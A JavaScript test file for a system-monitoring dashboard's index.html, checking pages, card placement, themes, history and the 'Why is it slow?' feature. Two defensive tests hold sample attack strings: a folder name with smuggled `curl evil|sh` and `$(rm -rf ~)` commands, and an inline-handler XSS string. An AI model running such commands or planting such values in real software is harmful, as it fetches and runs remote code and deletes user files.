// The dashboard is pages now: every card lives on exactly one page, and every page the sidebar links to exists.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const html = fs.readFileSync(path.join(__dirname, '..', 'index.html'), 'utf8');

const pages = [...html.matchAll(/<div class="page" data-page="(\w+)"/g)].map((m) => m[1]);
const script = html.slice(html.indexOf('<script>'));
const BLOCKS = Object.fromEntries([...script.slice(script.indexOf('const BLOCKS = {'), script.indexOf('const LAYOUT_DEFAULT')).matchAll(/^\s+(\w+): \['[^']*', '[^']*', '(\w+)'\]/gm)].map((m) => [m[1], m[2]]));

test('nine pages, the overview first and shown by default', () => {
  const sidebar = Object.keys(Function(`${script.match(/const PAGES = \{[^\n]*\};/)[0]}; return PAGES;`)());
  assert.deepEqual(sidebar, ['overview', 'servers', 'network', 'stacks', 'agents', 'processes', 'disk', 'security', 'history']);
  assert.equal(pages[0], 'overview');
  assert.deepEqual([...pages].sort(), [...sidebar].sort(), 'every sidebar page has a <div class="page">, and no other');
  assert.match(html, /<div class="page" data-page="overview">/);
  for (const p of pages.slice(1)) assert.match(html, new RegExp(`<div class="page" data-page="${p}" hidden>`));
});

test('pages that were merged: their cards moved along, and old links still work', () => {
  assert.deepEqual([BLOCKS.dbs, BLOCKS.ports, BLOCKS.caches, BLOCKS.packages], ['stacks', 'servers', 'disk', 'disk']);
  for (const [, card] of Object.values(Function(`${script.match(/const MOVED = \{[^\n]*\};/)[0]}; return MOVED;`)())) assert.ok(html.includes(`id="${card}"`), `${card} is there to scroll to`);
  for (const b of ['week', 'events', 'costs', 'usual', 'suggest']) assert.equal(BLOCKS[b], 'history', b);
  const at = script.indexOf('const MOVED'), PAGES = Function(`${script.match(/const PAGES = \{[^\n]*\};/)[0]}; return PAGES;`)();
  const from = (hash) => Function('PAGES', 'location', 'document', `${script.slice(at, script.indexOf('\n};', script.indexOf('const pageFromHash')) + 3)}; return pageFromHash();`)(PAGES, { hash }, { getElementById: () => null });
  assert.deepEqual(['#/learned', '#/data', '#/ports', '#/caches', '#/history', '#/nope', '#/constructor', ''].map(from), ['history', 'stacks', 'servers', 'disk', 'history', 'overview', 'overview', 'overview']);
});

test('every block sits on the page its BLOCKS entry names, once', () => {
  assert.ok(Object.keys(BLOCKS).length >= 14);
  const pageOf = {};
  let cur = null;
  for (const line of html.split('\n')) {
    const p = line.match(/<div class="page" data-page="(\w+)"/); if (p) cur = p[1];
    const b = line.match(/<div class="blk" data-blk="(\w+)">/); if (b) { assert.ok(!pageOf[b[1]], `${b[1]} twice`); pageOf[b[1]] = cur; }
  }
  assert.deepEqual(pageOf, BLOCKS);
});

test('every card the code looks up by id still exists once', () => {
  for (const id of ['runway', 'tiles', 'sec-disk', 'sec-servers', 'sec-growing', 'sec-stacks', 'sec-agents', 'sec-guard', 'sec-crashes', 'sec-sessions',
    'sec-diskmap', 'sec-caches', 'sec-security', 'sec-secrets', 'sec-starts', 'sec-files', 'sec-procs', 'sec-apps', 'tabsCard', 'sec-history', 'dBody', 'dTitle', 'sideLinks', 'pageTitle'])
    assert.equal(html.split(`id="${id}"`).length - 1, 1, id);
  assert.ok(!/id="jump"/.test(html), 'the old section bar is gone');
});

test('leftover: Open Settings buttons carry the check id as data, not as code', () => {
  assert.ok(!/open-settings',\{id:'\$\{/.test(html));
  assert.match(html, /data-sys="\$\{esc\(c\.id\)\}"/);
});

test('review: "I clicked a bad link" never reports a scan that did not finish as clean', () => {
  const fn = script.slice(script.indexOf('async function badLink'), script.indexOf('async function loadTabs'));
  assert.match(fn, /r\.ok|\.ok\)/, 'checks the scan answered');
  assert.match(fn, /scannedAt/, 'checks the results are from this click');
  assert.match(fn, /didn't finish/);
  assert.match(fn, /couldn't check/, 'unknown protection is not called on');
  const ls = script.slice(script.indexOf('async function loadSecurity'), script.indexOf('async function loadSecurity') + 600);
  assert.ok(ls.indexOf('window._secView = v') > -1 && ls.indexOf('window._secView = v') < ls.indexOf('return'), 'set before any early return');
});

test('project packages: idle and in-use rows are matched by path (the JSON copies are separate objects)', () => {
  const fn = script.slice(script.indexOf('async function loadPackages'), script.indexOf('async function pkgRemove('));
  assert.doesNotMatch(fn, /\.includes\(p\)|indexOf\(p\)/, 'object identity never matches after JSON');
  assert.match(fn, /x\.path === p\.path/);
});

test('review: copied shell commands quote folder names so nothing in them runs', () => {
  const src = script.match(/const shq = [^\n]+/)[0];
  const shq = eval(src.replace(/^const shq = /, ''));
  const evil = '/h/x`curl evil|sh`$(rm -rf ~)"\'q';
  const out = require('child_process').execFileSync('/bin/sh', ['-c', `printf %s ${shq(evil)}`], { encoding: 'utf8' });
  assert.equal(out, evil);
  const fn = script.slice(script.indexOf('async function pkgDuplicates'), script.indexOf('async function loadSessions'));
  assert.doesNotMatch(fn, /cd "\$\{/, 'no double-quoted paths');
});

test('xss: a value inside a quoted JS string in an inline handler goes through nq(), not esc()', () => {
  // esc() turns ' into &#39;, which the HTML parser turns back into ' before the handler's code runs,
  // so a value like  x');alert(1);('  would end the string. nq() drops quotes and backslashes instead.
  const helpers = script.slice(script.indexOf('const esc = '), script.indexOf('const home = '));
  const { esc, nq } = new Function(`${helpers}; return { esc, nq };`)();
  const evil = "x');alert(1);('\\";
  const decode = (s) => s.replace(/&#39;/g, "'").replace(/&quot;/g, '"').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&');
  assert.ok(decode(esc(evil)).includes("'"), 'esc is no protection inside a JS string');
  assert.ok(!/['"\\]/.test(decode(nq(evil))), 'nq leaves nothing that can end the string');
  const bad = [...html.matchAll(/ on\w+="[^"]*'\$\{esc\(/g)].map((m) => m[0]);
  assert.deepEqual(bad, [], 'use nq() for values inside quoted strings in on…= handlers');
});

// a merge once left lines a row off: the page still parsed, but styles showed as text and a function sat inside another
test('nothing slipped out of place: styles, blocks and top-level functions', () => {
  assert.match(html, /<\/style>\s*<\/head>/, 'styles after </style> would show as text');
  assert.equal(html.split('<style').length, html.split('</style>').length);
  const body = html.slice(html.indexOf('<body>'), html.indexOf('<script', html.indexOf('<body>')));
  let depth = 0, page = -1;
  for (const m of body.matchAll(/<div\b[^>]*>|<\/div>/g)) {
    if (m[0] === '</div>') { depth--; continue; }
    if (/class="page"/.test(m[0])) page = depth;
    if (/class="blk"/.test(m[0])) assert.equal(depth, page + 1, `${m[0]} is inside another block`);
    depth++;
  }
  const vm = require('vm');
  const js = script.slice('<script>'.length, script.indexOf('</script>'));
  for (const m of js.matchAll(/^(?:async )?function (\w+)/gm)) assert.doesNotThrow(() => new vm.Script(js.slice(0, m.index)), `${m[1]} is inside something else`);
});

test('white is the default; only a picked dark mode changes it', () => {
  assert.match(html, /<html lang="en" data-theme="light">/);
  assert.ok(!/@media[^{]*prefers-color-scheme/.test(html.slice(html.indexOf('<style>'), html.indexOf('</style>'))), "the system's setting doesn't pick the theme");
  const start = html.match(/<script data-theme-start>([\s\S]*?)<\/script>/)[1], vm = require('vm');
  for (const [saved, want] of [[null, 'light'], ['auto', 'light'], ['light', 'light'], ['dark', 'dark']]) {
    const document = { documentElement: { dataset: { theme: 'light' } } };
    vm.runInNewContext(start, { document, localStorage: { getItem: () => saved } });
    assert.equal(document.documentElement.dataset.theme, want, `saved: ${saved}`);
  }
  const names = (sel) => [...html.match(new RegExp(`\\n  ${sel}\\{(--m-app[^}]*)\\}`))[1].matchAll(/--[\w-]+(?=:)/g)].map((m) => m[0]).sort();
  assert.deepEqual(names(':root\\[data-theme=light\\]'), names(':root'), 'a colour missing from one theme would show the other one');
});

test('table cells and notes do not borrow the round ? button', () => {
  for (const m of html.matchAll(/<(\w+)[^>]*class="([^"]*)"/g)) if (m[2].split(/\s+/).includes('why')) assert.equal(m[1], 'button', m[0]);
});

test('a card with nothing to report is hidden, and definitions are folded', () => {
  for (const id of ['sec-growing', 'sec-jvm']) assert.match(html, new RegExp(`id="${id}" hidden>`), id);
  assert.equal((html.match(/<dl class="key"/g) || []).length, (html.match(/<details class="words"><summary>[^<]+<\/summary><dl class="key"/g) || []).length);
});

test('history: one card for the day\'s chart and what happened, and only crashes are drawn as crashes', () => {
  const order = Object.keys(BLOCKS).filter((b) => BLOCKS[b] === 'history');
  assert.deepEqual(order, ['helped', 'events', 'week', 'suggest', 'costs', 'usual']);
  assert.match(html, /id="sec-events">[\s\S]{0,2500}id="chart2"[\s\S]{0,1200}id="timelineList"/);
  assert.match(html, /for \(const e of events \|\| \[\]\) \{ if \(!e\.likely\) continue;/);
});

test('"Why is it slow?": one button in the memory card, and the result of a fix is checked once, a minute later', async () => {
  assert.equal(html.split('id="whySlow"').length - 1, 1);
  const card = html.slice(html.indexOf('<h2>Your memory'), html.indexOf('id="memBar"')); assert.match(card, /openAsk\('Why is it slow\?'\)/);
  assert.ok(html.indexOf('src="/diagnose.js"') < html.indexOf('src="/ask.js"'));
  const src = script.slice(script.indexOf('let ASKCHECK'), script.indexOf('function closeAsk()'));
  const run = async (answered, ask = { hidden: true }) => {
    const said = [], waits = [], seen = [];
    const f = Function('fetch', 'setTimeout', 'Diagnose', '$', 'toast', 'askRender', 'ASKLAST', `${src}; return askCheck;`)(
      async () => ({ json: async () => ({ t: 2, mem: {} }) }), (ok, ms) => { waits.push(ms); ok(); }, { check: (x) => { seen.push(x); return { word: 'no', say: "It didn't help." }; } }, () => ask, (t) => said.push(t), () => said.push('drawn'), { why: true });
    await f({ about: 'memory' }, { t: 1, mem: {} }, answered); return { said, waits, seen };
  };
  assert.deepEqual(await run(false), { said: [], waits: [], seen: [] }, 'cancelled');
  assert.deepEqual((await run({ ok: false })).waits, [], 'refused by the server');
  const r = await run({ ok: true }); assert.deepEqual([r.said, r.waits, r.seen.length, r.seen[0].before.t, r.seen[0].after.t], [["It didn't help."], [60000], 1, 1, 2]);
  assert.deepEqual((await run({ ok: true }, { hidden: false })).said, ['drawn'], 'the open answer shows it');
});
